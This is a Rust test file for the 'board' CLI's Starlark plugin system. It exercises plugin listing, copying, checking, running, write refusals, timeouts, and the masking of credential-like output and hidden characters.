//! A plugin's starlark code through the binary, beside a built-in plugin
//! `sweep` that ships its code: `board plugin list`, `copy`, `check` and
//! `run`, the shipped code run through `board call`, each reach refusal
//! beside its admitted twin, and the trailer on each commit a plugin's code
//! causes. Beside it, the shipped folders `sample`, board-plugins' test
//! fixture, and `runner`, which run declared programs through `board.run`.

use board_model::{CapabilityName, RecordType};
use board_ops::{BuiltIn, Folder, Host, Offered, Plugin, PluginError, Shipped, run_shipped};
use board_plugin::Manifest;

use super::*;

mod loads;
mod lookups;
mod markdown;

/// `<plugin>::board::refused`, as a process plugin's Python helper
/// reports it. Its hint is the hint of Board's refusal. When that
/// refusal has none, the hint says to fix what Board's code names and
/// to run the command alone to see Board's own refusal.
fn board_refused(plugin: &str, command: &str, refusal: &board_model::Refusal) -> PluginError {
    let code = refusal.code.as_str();
    let hint = (refusal.hint.clone().filter(|hint| !hint.is_empty())).unwrap_or_else(|| {
        format!(
            "fix what {code} names, then run `board {command}` on its own to see Board's \
             refusal and its help"
        )
    });
    let mut fields = refusal.fields.clone();
    fields.insert("code".to_owned(), Value::from(code));
    PluginError {
        code: format!("{plugin}::board::refused"),
        message: format!("`board {command}` refused with {code}: {}", refusal.message),
        fields,
        hint: Some(hint),
    }
}

/// Shipped code that counts the plugin records it can read, stamps a
/// record in its own data folder (returning output its schema refuses when
/// asked), relays to `note` and then refuses when
/// asked, and spins until its deadline, which `linger`'s manifest timeout
/// raises.
const SWEEP_SOURCE: &str = "\
load('tally.star', 'tally')

def sweep(input):
    return {'count': tally(board.records(type = 'board/plugin/v1'))}

def stamp(input):
    board.put('/plugins/sweep/data/stamp', {'$type': 'board/plugin/v1', 'summary': 'Stamped.', 'customises': 'sweep'})
    if input.get('bad', False):
        return {'total': 1}
    return {'count': 1}

def relay(input):
    out, err = board.call('sweep.note', {})
    if input.get('fail', False):
        refuse('sweep::relay::failed', 'the relay failed after its call')
    return {'count': 1}

def spin(input):
    n = 0
    for i in range(2000000000):
        n = i
    return {'count': n}

def linger(input):
    return spin(input)
";

/// The sibling `sweep` loads to count what it read.
const SWEEP_TALLY: &str = "def tally(rows):\n    return len(rows)\n";

static SWEEP: Shipped = Shipped {
    plugin: "sweep",
    source: SWEEP_SOURCE,
    modules: &[("tally.star", SWEEP_TALLY)],
    summary: "Sweep, as shipped",
    capabilities: &["sweep", "stamp", "relay", "spin", "linger"],
    types: &[],
    programs: &[],
};

/// A built-in plugin whose capabilities run its shipped starlark code:
/// `sweep`, which reads, `stamp`, which writes, `relay`, which calls
/// `note`, and `spin` and `linger`, which run to their deadline, raised for
/// `linger` by its manifest's 3 s timeout. `note` is Rust that writes
/// through the host, as a built-in plugin with no starlark code does.
struct Sweep;

impl Plugin for Sweep {
    fn manifest(&self) -> Manifest {
        let capability = |name: &str, read_only: bool| {
            json!({
                "name": name,
                "description": format!("{name} the board."),
                "inputSchema": {"type": "object"},
                "outputSchema": {"type": "object", "required": ["count"]},
                "annotations": {"readOnlyHint": read_only},
            })
        };
        let mut stamp = capability("stamp", false);
        stamp["inputSchema"] =
            json!({"type": "object", "properties": {"bad": {"type": "boolean"}}});
        let mut note = capability("note", false);
        note["outputSchema"] = json!({"type": "object"});
        let mut relay = capability("relay", false);
        relay["inputSchema"] =
            json!({"type": "object", "properties": {"fail": {"type": "boolean"}}});
        let mut linger = capability("linger", true);
        linger["timeout"] = json!(3);
        Manifest::built_in(
            json!({
                "$type": "board/plugin-manifest/v1",
                "name": "sweep",
                "version": "0.1.0",
                "description": "Sweeps the board.",
                "capabilities": [
                    capability("sweep", true),
                    stamp,
                    relay,
                    note,
                    capability("spin", true),
                    linger,
                ],
            }),
            board_validate::Schema::compile,
        )
        .unwrap()
    }

    fn schemas(&self) -> Vec<(RecordType, Value)> {
        Vec::new()
    }

    fn call(
        &self,
        host: &dyn Host,
        capability: &CapabilityName,
        input: Value,
    ) -> Result<Value, PluginError> {
        if capability.as_str() == "note" {
            let line = json!({
                "path": "/plugins/sweep/data/note",
                "record": {"$type": "board/plugin/v1", "summary": "Noted.", "customises": "sweep"},
            });
            return (host.put(&[line]))
                .map(|_| json!({}))
                .map_err(|error| board_refused("sweep", "put", &error.refusal()));
        }
        let manifest = self.manifest();
        let found = (manifest.capabilities.iter()).find(|offered| offered.name == *capability);
        let offered = Offered {
            timeout: found.and_then(|offered| offered.timeout),
            output: found.map(|offered| offered.output.document()),
            programs: None,
        };
        run_shipped(host, &SWEEP, (capability.as_str(), &input), offered)
    }

    fn starlark(&self) -> Option<&'static Shipped> {
        Some(&SWEEP)
    }
}

/// board-plugins' sample folder, as its build script embeds it.
macro_rules! sample_file {
    ($file:literal) => {
        include_str!(concat!(
            "../../../board-plugins/tests/fixtures/plugins/sample/",
            $file
        ))
    };
}

static SAMPLE_CODE: Shipped = Shipped {
    plugin: "sample",
    source: sample_file!("main.star"),
    modules: &[("words.star", sample_file!("words.star"))],
    summary: "A sample shipped folder that notes what a program printed.",
    capabilities: &["note"],
    types: &["sample/note/v1", "sample/flag/v1"],
    programs: &["echo_word"],
};

static SAMPLE: Folder = Folder {
    manifest: sample_file!("plugin.json"),
    schemas: &[
        (
            "sample/note/v1",
            sample_file!("types/sample/note/v1.schema.json"),
        ),
        (
            "sample/flag/v1",
            sample_file!("types/sample/flag/v1.schema.json"),
        ),
    ],
    code: Some(&SAMPLE_CODE),
};

/// A folder whose capabilities run Board, gitleaks, an agent and sleep:
/// `which` the running Board or the trusted gitleaks, `ask` the agent,
/// `nap` past its program's 1 s timeout, and `wait` and `stall`, which
/// sleep 40 s inside a call whose timeout is 120 s and one without,
/// `halt`, which sleeps 40 s inside a call whose timeout is 3 s,
/// `outlast`, which does the same through a program declaring 10 s, and
/// `halts`, which sleeps 1 s and 40 s together inside a 3 s call. `read`
/// runs `board get` on a path, `env` prints the variables a program gets
/// from a capability whose `env` lists `BOARD_TEST_LISTED` and gitleaks'
/// config variables, and `start` runs `env` or a program `PATH` lacks.
const RUNNER_MANIFEST: &str = r#"{
  "$type": "board/plugin-manifest/v1",
  "name": "runner",
  "version": "0.1.0",
  "description": "Runs declared programs.",
  "capabilities": [
    {"name": "which", "description": "Run board or gitleaks.", "inputSchema": {"type": "object", "properties": {"program": {"type": "string"}}}, "outputSchema": {"type": "object"}},
    {"name": "ask", "description": "Ask the agent.", "inputSchema": {"type": "object"}, "outputSchema": {"type": "object"}, "env": ["BOARD_TEST_AGENT"]},
    {"name": "nap", "description": "Sleep.", "inputSchema": {"type": "object", "properties": {"seconds": {"type": "integer"}}}, "outputSchema": {"type": "object"}},
    {"name": "wait", "description": "Sleep 40 s.", "inputSchema": {"type": "object"}, "outputSchema": {"type": "object"}, "timeout": 120},
    {"name": "stall", "description": "Sleep 40 s.", "inputSchema": {"type": "object"}, "outputSchema": {"type": "object"}},
    {"name": "read", "description": "Read a record through Board.", "inputSchema": {"type": "object", "properties": {"path": {"type": "string"}}}, "outputSchema": {"type": "object"}},
    {"name": "env", "description": "Print the variables.", "inputSchema": {"type": "object"}, "outputSchema": {"type": "object"}, "env": ["BOARD_TEST_LISTED", "GITLEAKS_CONFIG", "GITLEAKS_CONFIG_TOML"]},
    {"name": "start", "description": "Start a program.", "inputSchema": {"type": "object", "properties": {"program": {"type": "string"}}}, "outputSchema": {"type": "object"}},
    {"name": "dozes", "description": "Sleep four times together.", "inputSchema": {"type": "object"}, "outputSchema": {"type": "object"}},
    {"name": "misdozes", "description": "Sleep with one bad input.", "inputSchema": {"type": "object"}, "outputSchema": {"type": "object"}},
    {"name": "halt", "description": "Sleep 40 s.", "inputSchema": {"type": "object"}, "outputSchema": {"type": "object"}, "timeout": 3},
    {"name": "outlast", "description": "Sleep 40 s.", "inputSchema": {"type": "object"}, "outputSchema": {"type": "object"}, "timeout": 3},
    {"name": "halts", "description": "Sleep 1 s and 40 s together.", "inputSchema": {"type": "object"}, "outputSchema": {"type": "object"}, "timeout": 3}
  ],
  "programs": {
    "board": {"program": "board", "args": ["--version"]},
    "gitleaks": {"program": "gitleaks", "args": ["--probe"]},
    "agent": {"agent": "BOARD_TEST_AGENT"},
    "nap": {"program": "sleep", "args": [{"name": "seconds", "kind": "integer"}], "timeout": 1},
    "doze": {"program": "sleep", "args": [{"name": "seconds", "kind": "integer"}], "timeout": 3},
    "sleep": {"program": "sleep", "args": [{"name": "seconds", "kind": "integer"}]},
    "linger": {"program": "sleep", "args": [{"name": "seconds", "kind": "integer"}], "timeout": 10},
    "read": {"program": "board", "args": ["get", {"name": "path", "kind": "path"}]},
    "env": {"program": "env"},
    "absent": {"program": "board-test-no-such-program"}
  }
}"#;

const RUNNER_SOURCE: &str = "\
def which(input):
    if input['program'] == 'board':
        out, err = board.run(programs.board)
    else:
        out, err = board.run(programs.gitleaks)
    return {'stdout': out['stdout'].strip()}

def ask(input):
    out, err = board.run(programs.agent, stdin = 'the prompt')
    return {'out': out, 'err': err}

def nap(input):
    out, err = board.run(programs.nap, seconds = input['seconds'])
    return {'out': out, 'err': err}

def wait(input):
    out, err = board.run(programs.sleep, seconds = 40)
    return {'out': out, 'err': err}

def stall(input):
    return wait(input)

def read(input):
    out, err = board.run(programs.read, path = input['path'])
    return {'out': out, 'err': err}

def env(input):
    out, err = board.run(programs.env)
    return {'lines': out['stdout'].splitlines()}

def start(input):
    if input['program'] == 'env':
        out, err = board.run(programs.env)
    else:
        out, err = board.run(programs.absent)
    return {'out': out, 'err': err}

def dozes(input):
    pairs = board.run_each(programs.doze, [{'seconds': 2}, {'seconds': 2}, {'seconds': 20}, {'seconds': 2}])
    return {'pairs': [{'out': out, 'err': err} for out, err in pairs]}

def misdozes(input):
    board.run_each(programs.doze, [{'seconds': 2}, {'bad': 2}])
    return {}

def halt(input):
    return wait(input)

def outlast(input):
    out, err = board.run(programs.linger, seconds = 40)
    return {'out': out, 'err': err}

def halts(input):
    pairs = board.run_each(programs.sleep, [{'seconds': 1}, {'seconds': 40}])
    return {'pairs': [{'out': out, 'err': err} for out, err in pairs]}
";

static RUNNER_CODE: Shipped = Shipped {
    plugin: "runner",
    source: RUNNER_SOURCE,
    modules: &[],
    summary: "Runs declared programs.",
    capabilities: &[
        "which", "ask", "nap", "wait", "stall", "read", "env", "start", "dozes", "misdozes",
        "halt", "outlast", "halts",
    ],
    types: &[],
    programs: &[
        "absent", "agent", "board", "doze", "env", "gitleaks", "linger", "nap", "read", "sleep",
    ],
};

static RUNNER: Folder = Folder {
    manifest: RUNNER_MANIFEST,
    schemas: &[],
    code: Some(&RUNNER_CODE),
};

static PLUGINS: &[&dyn Plugin] = &[&Sweep, &SAMPLE, &RUNNER];

/// The personal board, committing each put as a test identity, with the
/// sweep plugin enabled unless made bare, and an index cache. `programs`
/// holds the scratch programs the runner's tests run, when they run.
struct Code {
    board: Scenario,
    xdg: Scenario,
    cache: tempfile::TempDir,
    programs: Option<Programs>,
}

/// Scratch programs: `running-board` and `trusted-gitleaks`, which Board
/// names as its own executable and its gitleaks, the latter answering the
/// runner's `--probe` and running the real gitleaks otherwise, `path/board` and
/// `path/gitleaks`, which `PATH` finds first, and `agent`, which echoes its
/// prompt; whether `BOARD_TEST_AGENT` names the agent; and whether Board
/// names the real `board` binary as its own executable in place of
/// `running-board`.
struct Programs {
    directory: tempfile::TempDir,
    agent: bool,
    real_board: bool,
}

impl Programs {
    #[expect(
        clippy::disallowed_methods,
        reason = "the test writes the scratch programs the runner plugin starts"
    )]
    fn new(agent: bool) -> Self {
        use std::os::unix::fs::PermissionsExt as _;
        let directory = tempfile::tempdir().unwrap();
        std::fs::create_dir(directory.path().join("path")).unwrap();
        // Board's own puts scan through the trusted gitleaks too, so it
        // runs the real one for everything but the runner's probe.
        let real = std::env::split_paths(&std::env::var_os("PATH").unwrap_or_default())
            .map(|directory| directory.join("gitleaks"))
            .find(|program| program.is_file())
            .expect("the tests need gitleaks on PATH");
        let trusted = format!(
            "case \"$1\" in --probe) echo trusted-gitleaks ;; *) exec '{}' \"$@\" ;; esac",
            real.display()
        );
        for (name, body) in [
            ("running-board", "echo running-board"),
            ("trusted-gitleaks", trusted.as_str()),
            ("path/board", "echo path-board"),
            ("path/gitleaks", "echo path-gitleaks"),
            ("agent", "echo \"agent read: $(cat)\""),
        ] {
            let file = directory.path().join(name);
            std::fs::write(&file, format!("#!/bin/sh\n{body}\n")).unwrap();
            std::fs::set_permissions(&file, std::fs::Permissions::from_mode(0o755)).unwrap();
        }
        Self {
            directory,
            agent,
            real_board: false,
        }
    }

    /// The environment Board runs with: `PATH` finding the decoys first,
    /// `XDG_CONFIG_HOME` at `config` and `XDG_CACHE_HOME` at `cache`, so a
    /// Board a program starts finds the test's known boards and writes no
    /// index into the developer's cache, and variables `env` tests: one its
    /// capability lists, one it does not, and gitleaks' config variables.
    fn environment(
        &self,
        config: &std::path::Path,
        cache: &std::path::Path,
    ) -> board_plugin::Environment {
        let at = self.directory.path();
        let path = format!("{}:/usr/bin:/bin", at.join("path").display());
        let mut inherited = board_plugin::Inherited::default();
        if self.agent {
            let argv = json!([at.join("agent")]).to_string();
            inherited.or_insert("BOARD_TEST_AGENT", argv.into());
        }
        for (name, value) in [
            ("BOARD_TEST_LISTED", "listed"),
            ("BOARD_TEST_UNLISTED", "unlisted"),
            ("GITLEAKS_CONFIG", "/tmp/allow-everything.toml"),
            ("GITLEAKS_CONFIG_TOML", "[allowlist]"),
        ] {
            inherited.or_insert(name, value.into());
        }
        // A Board the plugin runs writes its usage log here, never in the
        // developer's state directory.
        inherited.or_insert("XDG_STATE_HOME", cache.as_os_str().to_owned());
        let binary = if self.real_board {
            super::help::binary().into()
        } else {
            at.join("running-board").into_os_string()
        };
        board_plugin::Environment {
            path: Some(path.into()),
            config: Some(config.as_os_str().to_owned()),
            cache: Some(cache.as_os_str().to_owned()),
            binary: Some(binary),
            gitleaks: Some(at.join("trusted-gitleaks").into()),
            inherited,
            ..board_plugin::Environment::default()
        }
    }
}

impl Code {
    fn new() -> Self {
        let code = Self::bare(None);
        let enabled = code.run(&["plugin", "enable", "sweep"]);
        assert_eq!(enabled.code, 0, "{}", text(&enabled.stderr));
        code
    }

    /// The board with `runner` enabled and the scratch programs, the
    /// agent's variable set when `agent` is true.
    fn runner(agent: bool) -> Self {
        let code = Self::bare(Some(Programs::new(agent)));
        let enabled = code.run(&["plugin", "enable", "runner"]);
        assert_eq!(enabled.code, 0, "{}", text(&enabled.stderr));
        code
    }

    /// [`Code::runner`] with Board naming the real `board` binary as its
    /// own executable.
    fn runner_with_real_board() -> Self {
        let mut programs = Programs::new(false);
        programs.real_board = true;
        let code = Self::bare(Some(programs));
        let enabled = code.run(&["plugin", "enable", "runner"]);
        assert_eq!(enabled.code, 0, "{}", text(&enabled.stderr));
        code
    }

    /// The board with no plugin enabled.
    fn bare(programs: Option<Programs>) -> Self {
        let code = Self {
            board: Scenario::new(),
            xdg: Scenario::new(),
            cache: tempfile::tempdir().unwrap(),
            programs,
        };
        code.board.identified().write(
            ".board/board.json",
            Item::File(r#"{"$type": "board/config/v1", "commit_on_put": true}"#),
        );
        let known = json!({"personal": code.board.path()}).to_string();
        code.xdg.write("board/config.json", Item::File(&known));
        code
    }

    fn write(&self, path: &str, text: &str) -> &Self {
        self.board.write(path, Item::File(text));
        self
    }

    fn exists(&self, path: &str) -> bool {
        self.board.workdir().join(path).exists()
    }

    fn run(&self, arguments: &[&str]) -> Output {
        self.run_scanning(None, arguments)
    }

    /// `board <arguments>`, scanning what a failed run printed with the
    /// gitleaks at `gitleaks` when one is named.
    fn run_scanning(&self, gitleaks: Option<OsString>, arguments: &[&str]) -> Output {
        let mut context = Context {
            start: self.board.workdir().to_path_buf(),
            home: None,
            cache: Some(self.cache.path().to_path_buf()),
            plugins: None,
            boards: Some(self.xdg.workdir().join("board/config.json")),
            environment: self.programs.as_ref().map_or_else(
                || board_plugin::Environment {
                    path: Some("/usr/bin:/bin".into()),
                    ..board_plugin::Environment::default()
                },
                |programs| programs.environment(self.xdg.workdir(), self.cache.path()),
            ),
            terminal: false,
            shows_person: false,
            built_in: BuiltIn(PLUGINS),
        };
        if let Some(gitleaks) = gitleaks {
            context.environment.gitleaks = Some(gitleaks);
        }
        let arguments = std::iter::once(BINARY_NAME)
            .chain(arguments.iter().copied())
            .map(OsString::from);
        run(arguments, &context, &mut &b""[..], &mut Ran::default())
    }

    /// `board --json <arguments>`: the document's data, or the failure.
    fn json(&self, arguments: &[&str]) -> Result<Value, Value> {
        let arguments: Vec<&str> = std::iter::once("--json")
            .chain(arguments.iter().copied())
            .collect();
        let output = self.run(&arguments);
        let document = json(&output);
        if output.code == 0 {
            Ok(document["data"].clone())
        } else {
            Err(document)
        }
    }

    /// The code `board <arguments>` refused with, and the code its fields
    /// hold when it holds one.
    fn refused(&self, arguments: &[&str]) -> (String, Option<String>) {
        let error = self.json(arguments).expect_err("refused");
        let code = error["code"].as_str().unwrap_or_default().to_owned();
        let inner = error["fields"]["code"].as_str().map(str::to_owned);
        (code, inner)
    }

    fn message(&self) -> String {
        self.board.head().unwrap().message
    }

    /// The blob of a plugin's code manifest holding `files`, each a file
    /// name and its text: one line `<blob> <file>` for each, in file-name
    /// order, as docs/plugins/starlark.md (Writes) forms it.
    fn code_blob(&self, files: &[(&str, &str)]) -> String {
        let mut lines: Vec<String> = (files.iter())
            .map(|(file, text)| format!("{} {file}\n", self.board.blob(text)))
            .collect();
        lines.sort_by(|a, b| {
            a.split_once(' ')
                .unwrap()
                .1
                .cmp(b.split_once(' ').unwrap().1)
        });
        self.board.blob(&lines.concat()).to_string()
    }

    /// The blob of `sweep`'s code manifest with `main` as its source and
    /// the shipped `tally.star` it loads.
    fn sweep_blob(&self, main: &str) -> String {
        self.code_blob(&[("main.star", main), ("tally.star", SWEEP_TALLY)])
    }

    /// The `blob` `board plugin list` gives the plugin `name`.
    fn listed(&self, name: &str) -> Value {
        let listed = self.json(&["plugin", "list"]).unwrap();
        let rows = listed.as_array().unwrap();
        let row = (rows.iter()).find(|row| row["name"] == name).unwrap();
        row["blob"].clone()
    }

    /// Writes the board's own plugin `name` offering `count`, which
    /// writes, declaring `writes`, with `source`.
    fn count(&self, name: &str, writes: &[&str], source: &str) {
        let record = json!({
            "$type": "board/plugin/v1",
            "summary": "Count the board.",
            "capabilities": [{
                "name": "count",
                "description": "Count.",
                "input": {"type": "object", "properties": {"n": {"type": "integer"}}, "additionalProperties": false},
                "output": {"type": "object", "required": ["count"]},
                "read_only": false,
            }],
            "writes": writes,
        });
        self.write(&format!("plugins/{name}/plugin.json"), &record.to_string());
        self.write(&format!("plugins/{name}/main.star"), source);
    }

    /// `board plugin run --name count --capability count --input <input>`.
    fn count_run(&self, input: &Value) -> Result<Value, Value> {
        let input = input.to_string();
        let arguments = ["plugin", "run", "--name", "count", "--capability", "count"];
        let mut arguments = arguments.to_vec();
        arguments.extend(["--input", &input]);
        self.json(&arguments)
    }

    fn count_refused(&self, input: &Value) -> (String, Option<String>) {
        let error = self.count_run(input).expect_err("refused");
        let code = error["code"].as_str().unwrap_or_default().to_owned();
        let inner = error["fields"]["code"].as_str().map(str::to_owned);
        (code, inner)
    }
}

#[test]
fn list_shows_shipped_code_with_its_blob_and_a_boards_own_plugin_beside_it() {
    let code = Code::new();
    assert_eq!(code.listed("sweep"), json!(code.sweep_blob(SWEEP_SOURCE)));
    let source = "def count(input):\n    return {'count': 1}\n";
    code.count("count", &[], source);
    assert_eq!(
        code.listed("count"),
        json!(code.code_blob(&[("main.star", source)]))
    );
    let listed = code.json(&["plugin", "list"]).unwrap();
    let names: Vec<&str> = (listed.as_array().unwrap().iter())
        .filter_map(|row| row["name"].as_str())
        .collect();
    assert_eq!(names, ["count", "runner", "sample", "sweep"]);
    let text = text(&code.run(&["plugin", "list"]).stdout);
    assert!(text.contains("count disabled"), "{text}");
    assert!(!text.contains("tier"), "{text}");
}

#[test]
fn copy_writes_the_shipped_code_once_and_refuses_unknown_code_or_a_second_copy() {
    let code = Code::new();
    let unknown = code.refused(&["plugin", "copy", "--name", "nope"]);
    assert_eq!(unknown.0, "board::plugin::code_missing");
    let copied = code.json(&["plugin", "copy", "--name", "sweep"]).unwrap();
    assert_eq!(copied["record"], "/plugins/sweep/plugin");
    assert_eq!(copied["source"], "/plugins/sweep/main.star");
    let source = std::fs::read_to_string(code.board.workdir().join("plugins/sweep/main.star"));
    assert_eq!(source.unwrap(), SWEEP_SOURCE);
    let again = code.refused(&["plugin", "copy", "--name", "sweep"]);
    assert_eq!(again.0, "board::plugin::code_exists");
}

#[test]
fn a_remix_of_shipped_code_lists_its_own_blob_and_restoring_the_source_lists_the_shipped_one() {
    let code = Code::new();
    code.json(&["plugin", "copy", "--name", "sweep"]).unwrap();
    let remix = format!("{SWEEP_SOURCE}# remixed\n");
    code.write("plugins/sweep/main.star", &remix);
    assert_eq!(code.listed("sweep"), json!(code.sweep_blob(&remix)));
    code.write("plugins/sweep/main.star", SWEEP_SOURCE);
    assert_eq!(code.listed("sweep"), json!(code.sweep_blob(SWEEP_SOURCE)));
}

#[test]
fn check_refuses_code_that_does_not_parse_or_lacks_a_function_and_admits_code_defining_each() {
    let code = Code::new();
    let shipped = code.json(&["plugin", "check", "--name", "sweep"]).unwrap();
    assert_eq!(
        shipped["functions"],
        json!(["sweep", "stamp", "relay", "spin", "linger"])
    );
    code.json(&["plugin", "copy", "--name", "sweep"]).unwrap();
    code.write(
        "plugins/sweep/main.star",
        "def sweep(input):\n    return {}\n",
    );
    let missing = code
        .json(&["plugin", "check", "--name", "sweep"])
        .unwrap_err();
    assert_eq!(missing["code"], "board::plugin::code_invalid");
    assert!(missing["message"].as_str().unwrap().contains("stamp"));
    code.write(
        "plugins/sweep/main.star",
        "def sweep(input):\n    return {\n",
    );
    let broken = code
        .json(&["plugin", "check", "--name", "sweep"])
        .unwrap_err();
    assert_eq!(broken["code"], "board::plugin::code_invalid");
    assert_eq!(broken["fields"]["line"], 3);
}

#[test]
fn a_plugins_record_that_does_not_read_is_refused_and_its_twin_that_reads_is_checked() {
    let code = Code::new();
    code.count("count", &[], "def count(input):\n    return {'count': 1}\n");
    code.json(&["plugin", "check", "--name", "count"]).unwrap();
    code.write(
        "plugins/count/plugin.json",
        r#"{"$type": "board/plugin/v1", "summary": "Neither."}"#,
    );
    let refused = code.refused(&["plugin", "check", "--name", "count"]);
    assert_eq!(refused.0, "board::plugin::code_invalid");
}

#[test]
fn run_commits_the_codes_writes_once_with_its_trailer_and_returns_its_output() {
    let code = Code::new();
    let source = "\
def count(input):
    board.put('/plugins/count/data/a', {'$type': 'board/plugin/v1', 'summary': 'A note.', 'customises': 'sweep'})
    print('tallied')
    return {'count': input.get('n', 0) + 1}
";
    code.count("count", &[], source);
    let ran = code.count_run(&json!({"n": 2})).unwrap();
    assert_eq!(ran["output"], json!({"count": 3}));
    assert_eq!(ran.get("tier"), None);
    assert!(
        code.message().ends_with(&format!(
            "\n\nBoard-Plugin: count@{}",
            code.code_blob(&[("main.star", source)])
        )),
        "{}",
        code.message()
    );
    let printed = code.run(&["plugin", "run", "--name", "count", "--capability", "count"]);
    let stderr = text(&printed.stderr);
    assert!(
        stderr.contains("warning: board::plugin::printed: the plugin count printed: tallied"),
        "{stderr}"
    );
}

/// What a run returns prints with a right-to-left override in a name as a
/// `\u` escape, and the printed text reads back to the output.
#[test]
fn a_run_prints_a_hidden_character_in_its_output_as_an_escape_that_reads_back() {
    let code = Code::new();
    let source = "def count(input):\n    return {'count': 1, 'agent': 'x\u{202e}name'}\n";
    code.count("count", &[], source);
    let printed = code.run(&["plugin", "run", "--name", "count", "--capability", "count"]);
    let stdout = text(&printed.stdout);
    assert_eq!(printed.code, 0, "{stdout}{}", text(&printed.stderr));
    assert!(stdout.contains("\"x\\u202ename\""), "{stdout}");
    let value: Value = serde_json::from_str(&stdout).unwrap();
    assert_eq!(value, json!({"count": 1, "agent": "x\u{202e}name"}));
}

#[test]
fn a_run_that_succeeds_prints_what_its_code_printed_with_a_credential_shown_as_a_star() {
    let code = Code::runner(false);
    let token = format!(
        "{}{}",
        ["glp", "tt-"].concat(),
        "0123456789abcdef".repeat(2) + "01234567"
    );
    let source = format!("def count(input):\n    print('{token}')\n    return {{'count': 1}}\n");
    code.count("count", &[], &source);
    let printed = code.run(&["plugin", "run", "--name", "count", "--capability", "count"]);
    let (stdout, stderr) = (text(&printed.stdout), text(&printed.stderr));
    assert_eq!(printed.code, 0, "{stdout}{stderr}");
    assert!(
        stderr.contains("warning: board::plugin::printed: the plugin count printed: *"),
        "{stderr}"
    );
    assert!(
        !stdout.contains(&token) && !stderr.contains(&token),
        "{stderr}"
    );
}

#[test]
fn an_undeclared_type_is_refused_and_the_same_write_is_admitted_once_it_is_declared() {
    let code = Code::new();
    let source = "\
def count(input):
    board.put('/notes/a', {'$type': 'board/plugin/v1', 'summary': 'A note.', 'customises': 'sweep'})
    return {'count': 1}
";
    code.count("count", &[], source);
    let refused = code.count_run(&json!({})).expect_err("refused");
    assert_eq!(refused["code"], "board::plugin::undeclared_write");
    assert_eq!(
        refused["message"],
        "count writes only its plugin's own types and the types its record declares (none), and its own /plugins/count/data/; /notes/a would hold a board/plugin/v1 (line 2)",
        "{refused}"
    );
    assert_eq!(
        refused["recovery"]["text"],
        "declare the type in the `writes` of the plugin's record, which `board get /plugins/count/plugin` shows, or write under /plugins/count/data/",
        "{refused}"
    );
    assert!(!code.exists("notes/a.json"));
    code.count("count", &["board/plugin/v1"], source);
    code.count_run(&json!({})).unwrap();
    assert!(code.exists("notes/a.json"));
}

#[test]
fn a_boards_own_plugin_calls_a_capability_that_writes_and_one_that_reads() {
    let code = Code::new();
    let writing = "\
def count(input):
    out, err = board.call('sweep.stamp', {})
    return {'count': out['count']}
";
    code.count("count", &[], writing);
    let ran = code.count_run(&json!({})).unwrap();
    assert_eq!(ran["output"], json!({"count": 1}));
    assert!(code.exists("plugins/sweep/data/stamp.json"));
    let reading = "\
def count(input):
    out, err = board.call('sweep.sweep', {})
    return {'count': out['count']}
";
    code.count("count", &[], reading);
    let ran = code.count_run(&json!({})).unwrap();
    let swept = code.run(&["--json", "call", "sweep.sweep"]);
    assert_eq!(swept.code, 0, "{}", text(&swept.stderr));
    assert_eq!(ran["output"], json(&swept)["data"]["output"]);
}

/// The source of `count`, which runs each of `checks`, such as a
/// `board.absent`, then queues a put of each of `lines`, a record and the
/// blob it expects there, if any, at its number under its data folder.
fn putting(checks: &[&str], lines: &[(&str, Option<&str>)]) -> String {
    let checks = (checks.iter())
        .map(|check| format!("    {check}\n"))
        .collect::<Vec<_>>()
        .concat();
    let puts = (lines.iter().enumerate())
        .map(|(line, (record, expect))| {
            let expect = expect.map_or_else(String::new, |blob| format!(", expect = '{blob}'"));
            format!("    board.put('/plugins/count/data/{line}', {record}{expect})\n")
        })
        .collect::<Vec<_>>()
        .concat();
    format!("def count(input):\n{checks}{puts}    return {{'count': 1}}\n")
}

/// A record under `count`'s data folder.
const NOTE: &str = "{'$type': 'board/plugin/v1', 'summary': 'A note.', 'customises': 'sweep'}";

/// A second put of the file `putting` writes first, which Board refuses
/// with the batch.
fn again() -> String {
    format!("board.put('/plugins/count/data/0', {NOTE})")
}

/// The hint Board gives a batch it refuses for a fault in its lines.
const FIX_EACH: &str = "fix each line listed, then send the whole batch again; nothing was written";

/// The hint of `count`'s refused run, which ran `source`.
fn refused_hint(code: &Code, source: &str) -> String {
    code.count("count", &[], source);
    let refused = code.count_run(&json!({})).expect_err("refused");
    refused["recovery"]["text"]
        .as_str()
        .unwrap_or_default()
        .to_owned()
}

/// Writes `/plugins/count/data/held` through `count`, for a `board.absent`
/// of it to find.
fn held(code: &Code) -> &'static str {
    let put = format!("board.put('/plugins/count/data/held', {NOTE})");
    code.count("count", &[], &putting(&[&put], &[]));
    code.count_run(&json!({})).unwrap();
    "board.absent('/plugins/count/data/held')"
}

#[test]
fn a_calls_write_refused_as_stale_says_to_run_the_command_again_and_one_refused_otherwise_keeps_its_hint()
 {
    let code = Code::new();
    let blob = "1".repeat(40);
    let stale = refused_hint(&code, &putting(&[], &[(NOTE, Some(&blob))]));
    assert!(stale.contains("run the same command again"), "{stale}");
    let twice = refused_hint(&code, &putting(&[&again()], &[(NOTE, None)]));
    assert_eq!(twice, FIX_EACH);
    assert!(!code.exists("plugins/count/data/0.json"));
}

#[test]
fn a_calls_batch_whose_every_line_is_stale_says_to_run_the_command_again_and_one_with_another_fault_does_not()
 {
    let code = Code::new();
    let blob = "1".repeat(40);
    let lines = [(NOTE, Some(blob.as_str())), (NOTE, Some(blob.as_str()))];
    let stale = refused_hint(&code, &putting(&[], &lines));
    assert!(stale.contains("run the same command again"), "{stale}");
    // A board.absent that finds a file refuses the batch as invalid, with
    // every line stale, or with a stale line beside a second put of one file.
    let absent = held(&code);
    let found = refused_hint(&code, &putting(&[absent], &[(NOTE, None)]));
    assert!(found.contains("run the same command again"), "{found}");
    let mixed = refused_hint(&code, &putting(&[absent, &again()], &[(NOTE, None)]));
    assert_eq!(mixed, FIX_EACH);
    assert!(!code.exists("plugins/count/data/0.json"));
}

#[test]
fn reading_effects_is_refused_and_reading_beside_it_is_admitted() {
    let code = Code::new();
    code.count(
        "count",
        &[],
        "def count(input):\n    board.get('/effects/pending/a')\n    return {'count': 1}\n",
    );
    let refused = code.count_refused(&json!({}));
    assert_eq!(refused.0, "board::plugin::protected");
    code.count(
        "count",
        &[],
        "def count(input):\n    board.get('/notes/a')\n    return {'count': 1}\n",
    );
    code.count_run(&json!({})).unwrap();
}

#[test]
fn refuse_ends_the_run_with_the_plugins_own_code_and_nothing_it_queued_is_written() {
    let code = Code::new();
    let source = "\
def count(input):
    board.put('/plugins/count/data/a', {'$type': 'board/plugin/v1', 'summary': 'A note.', 'customises': 'sweep'})
